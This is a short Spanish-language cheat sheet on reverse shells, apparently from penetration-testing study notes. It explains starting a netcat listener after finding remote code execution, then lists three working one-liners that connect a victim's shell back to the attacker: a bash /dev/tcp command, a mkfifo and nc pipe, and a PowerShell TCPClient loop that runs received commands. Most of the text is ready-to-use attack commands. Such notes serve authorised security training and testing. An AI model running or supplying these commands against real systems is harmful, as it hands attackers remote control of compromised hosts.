# Reverse Shell

Una `Reverse Shell`es el tipo de shell más común, ya que es el método más rápido y sencillo para obtener el control de un host comprometido. Una vez que identificamos una vulnerabilidad en el host remoto que permite la ejecución remota de código, podemos iniciar `netcat`como receptor en nuestra máquina que escuche en un puerto específico, por ejemplo, el puerto `1234`. Con este receptor activo, podemos ejecutar un `reverse shell command`que conecta el shell del sistema remoto (es decir, `Bash`o) `PowerShell`con nuestro `netcat`receptor, lo que nos proporciona una conexión inversa a través del sistema remoto.

## Escucha por Netcat:

```sh
nc -lnvp <port>
```

* -l: Modo escucha, para esperar una conexión para comunicarse con nosotros.
* -n: Deshabilite la resolución DNS y conéctese únicamente desde/hacia IP para acelerar la conexión.
* -v: Modo detallado, para que sepamos cuando recibimos una conexión.
* -p: El número de puerto por el que está escuchando y se debe enviar la conexión inversa.

## Comandos de reverse shell:

```bash
bash -c 'bash -i >& /dev/tcp/<lhost>/<lport> 0>&1'
```

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <lhost> <lport> >/tmp/f
```

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('<lhost>',<lport>);$s = $client.GetStream();[byte[]]$b = 0..65535|%{0};while(($i = $s.Read($b, 0, $b.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0, $i);$sb = (iex $data 2>&1 | Out-String );$sb2 = $sb + 'PS ' + (pwd).Path + '> ';$sbt = ([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$client.Close()"
```

